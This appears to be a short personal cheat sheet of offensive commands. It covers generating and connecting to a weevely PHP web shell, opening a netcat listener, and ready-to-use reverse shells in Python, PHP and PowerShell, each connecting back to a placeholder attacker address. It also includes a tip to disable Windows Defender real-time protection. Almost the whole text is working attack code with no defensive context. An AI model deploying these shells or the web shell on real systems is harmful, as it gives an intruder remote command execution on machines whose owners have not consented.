weevely generate passwd filename.php

weevely http://ipaddr/pathtouploadedphp weevely password

if missing python dependencies follow https://medium.com/@hackmyth24/fixing-weevely-on-kali-linux-python-3-13-complete-guide-d3c76ddd476d



reverse shells
on device connecting from nc -nlvp port#

then on the connecting to device do one of the following options

#
#


if python run
python -c 'import pty;import socket,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("Kali-IP",443));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/bash")'



#
#


if php file/webshell run 

<?php
$ip = 'KALI_IP';   // connecting from ip
$port = 4449;      // 

$sock = fsockopen($ip, $port);
if (!$sock) { die(); }

$descriptorspec = array(
    0 => $sock,
    1 => $sock,
    2 => $sock
);

// run an interactive shell
$proc = proc_open('/bin/bash -i', $descriptorspec, $pipes);

if (!is_resource($proc)) {
    fclose($sock);
    die();
}

// keep the process alive while the socket is open
while (!feof($sock)) {
    usleep(100000);
}
proc_close($proc);
fclose($sock);
?>



#
#



if windows powershell run  (this only works if windows defender is off, whch can be done in windows security, virus and threat, manage, real time protection)

powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
